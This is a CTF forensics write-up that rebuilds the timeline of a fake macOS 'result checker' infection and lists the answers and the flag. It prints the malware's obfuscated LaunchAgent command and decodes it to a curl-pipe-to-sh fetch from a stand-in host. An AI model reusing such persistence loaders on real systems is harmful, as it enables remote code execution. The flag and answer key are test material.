# Challenge Analysis: Gatekeeper Was Being Dramatic

## Problem Overview
- **Category:** Forensics
- **Points:** 500 (362 dynamic)
- **Author:** ductf
- **Description:**
  A first-year double-clicked a "DU Result Checker" the night before results day.
  It said the warnings were just Gatekeeper being dramatic. It said a lot of things.
  
  The machine kept quieter notes: when the checker arrived, how it was let in, when
  it first woke, and what it whispers home.
  
  Rebuild the night, second by second.
  
  Famous last words, right up there with 'bhai ekta deadline extend korbe'.

- **Attached Files:**
  - `forensics_gatekeeper-was-being-dramatic.zip` (`files/forensics_gatekeeper-was-being-dramatic.zip`)
- **Interactive Verification Instance:**
  - `https://mactriage-020fa1830a4c.inst.mock.ductf.com`
  - Portal Title: **University of Dhaka — Incident Response Desk**

---

## Extracted Triage Artifacts

The archive `du-macbook-triage.tar.gz` contained macOS triage forensic artifacts from user `rumel`:
1. `triage/logs/unified-log-excerpt.txt`: Unified logging stream excerpt for launchd and helper processes.
2. `triage/Users/rumel/.zsh_history`: Shell command history with Unix epoch timestamps.
3. `triage/Users/rumel/Library/Preferences/com.apple.LaunchServices.QuarantineEventsV2`: SQLite database tracking quarantined downloads.
4. `triage/Users/rumel/Library/Safari/History.db`: SQLite database of Safari web browsing history.
5. `triage/Users/rumel/Library/Application Support/Knowledge/knowledgeC.db`: CoreDuet Knowledge SQLite database tracking application focus and activity.
6. `triage/Users/rumel/Library/Preferences/com.du.resultchecker.plist`: Binary property list holding malware installation state and device identification.
7. `triage/Users/rumel/Library/LaunchAgents/com.du.resultchecker.agent.plist`: LaunchAgent property list configuring background persistence and beaconing.

---

## Artifact Analysis & Timeline Correlation

### 1. Quarantine & Download Event (`QuarantineEventsV2`)
Querying `LSQuarantineEvent`:
- Identifier: `F00D`
- Cocoa Timestamp: `814090530.0`
- Timestamp conversion:
  $$\text{Unix Epoch} = 814090530 + 978307200 = 1792397730$$
  $$\text{UTC Time} = \text{2026-10-19 08:15:30 UTC}$$
  $$\text{Local Time (GMT+6)} = \text{2026-10-19 14:15:30}$$
- Downloaded URL: `https://result-cdn.ductf.example/pkg/DU-Result-Checker.dmg`
- Referrer / Origin URL: `https://results.du-exam.example/download`
- Agent Name: `Safari` (`com.apple.Safari`)

Safari history (`History.db`) confirms visit to `https://results.du-exam.example/download` at visit time `814090530.0` (`2026-10-19 08:15:30 UTC`).

### 2. Manual Gatekeeper Bypass (`.zsh_history`)
From `~/.zsh_history`:
```zsh
: 1792397800:0;cd ~/Downloads
: 1792397825:0;xattr -d com.apple.quarantine "DU Result Checker.app"
: 1792397840:0;chmod +x "DU Result Checker.app/Contents/MacOS/DU Result Checker"
: 1792397855:0;open "DU Result Checker.app"
: 1792398455:0;pbpaste | head
```
- At timestamp `1792397825` (`2026-10-19 08:17:05 UTC` / `14:17:05 GMT+6`):
  The user manually stripped Gatekeeper's quarantine attribute (`xattr -d com.apple.quarantine`).
  This is the moment the user "waved it past the guard by hand".
- At timestamp `1792397855` (`2026-10-19 08:17:35 UTC` / `14:17:35 GMT+6`):
  The user launched the application (`open "DU Result Checker.app"`).

### 3. Malware Persistence & Beaconing Configuration (`plist` files)
1. `com.du.resultchecker.plist`:
   ```python
   {
       'SUEnableAutomaticChecks': False,
       'deviceTag': '9b1f2a',
       'installTimestamp': 814090787.0,
       'lastResult': 'PENDING'
   }
   ```
   - `installTimestamp`: `814090787.0` $\rightarrow$ Unix `1792397987` $\rightarrow$ `2026-10-19 08:19:47 UTC` (`14:19:47 GMT+6`).
   - `deviceTag`: `9b1f2a`

2. `com.du.resultchecker.agent.plist`:
   - `ProgramArguments`:
     ```sh
     /bin/sh -c 'echo 3d67326367774849684a6a5a7849574f7649324c6c784763744647656c35695a304e57646b356963764a6e637031574c307857647a566d637638694f775248646f424354544e6e5a7441436279563359 | xxd -r -p | rev | base64 --decode | /bin/sh'
     ```
   - Decoding the pipeline:
     1. Unhexing the hex string
     2. Reversing the byte string
     3. Base64 decoding
     $$\text{Decoded Command: } \texttt{curl -fsSL http://result-mirror.ductf.example/b/9b1f2a | sh}$$
   - The token whispered home in the URL path is `9b1f2a`.
   - `RunAtLoad`: `True`
   - `StartInterval`: `1800` (every 30 minutes)

### 4. Process Execution & First Wake (`unified-log-excerpt.txt`)
From `unified-log-excerpt.txt`:
```text
2026-10-19 14:18:02.000000+0600  0x1a2b     Default     0x0                  1      0    com.apple.Safari: (Safari) quit
2026-10-19 14:19:30.000000+0600  0x1a2b     Default     0x0                  1      0    com.apple.xpc.launchd[1]: (com.apple.cfprefsd) loaded
2026-10-19 14:19:47.000000+0600  0x1a2b     Default     0x0                  1      0    com.apple.xpc.launchd[1]: (user/501/com.du.resultchecker.agent) Service instance exited; first load via RunAtLoad
2026-10-19 14:20:05.000000+0600  0x1a2b     Default     0x0                  1      0    com.du.resultchecker.helper[904]: posix_spawn /bin/sh
2026-10-19 14:49:47.000000+0600  0x1a2b     Default     0x0                  1      0    com.apple.xpc.launchd[1]: (user/501/com.du.resultchecker.agent) scheduled wake (StartInterval=1800)
```
- First autonomous wake under launchd via `RunAtLoad`:
  `2026-10-19 14:19:47.000000+0600` $\rightarrow$ `2026-10-19 08:19:47 UTC`.

---

## Answering the Incident Response Desk

| # | Question | Source Artifact & Calculation | Answer |
|---|---|---|---|
| **Q1** | *When did the checker arrive on the machine? (UTC, YYYY-MM-DD HH:MM:SS)* | `LSQuarantineEvent` timestamp `814090530.0` Cocoa seconds | `2026-10-19 08:15:30` |
| **Q2** | *What token does the checker whisper home?* | `com.du.resultchecker.plist` (`deviceTag`) and decoded LaunchAgent command (`/b/9b1f2a`) | `9b1f2a` |
| **Q3** | *When did it first wake on its own? (UTC, YYYY-MM-DD HH:MM:SS)* | `unified-log-excerpt.txt` `RunAtLoad` event at `14:19:47+0600` | `2026-10-19 08:19:47` |
| **Q4** | *How many seconds passed between its arrival and its first wake?* | Arrival: `08:15:30 UTC` (`1792397730`)<br>First wake: `08:19:47 UTC` (`1792397987`)<br>$1792397987 - 1792397730 = 257$ seconds | `257` |
| **Q5** | *The user waved it past the guard by hand. How many seconds before its first wake?* | Waved past guard: `xattr -d com.apple.quarantine` at `08:17:05 UTC` (`1792397825`)<br>First wake: `08:19:47 UTC` (`1792397987`)<br>$1792397987 - 1792397825 = 162$ seconds | `162` |

---

## Solved Flag

```text
DUCTF{the_Fak3_R35U17_cH3cker_13ft_4_loNg_p4P3R_7ra1l}
```
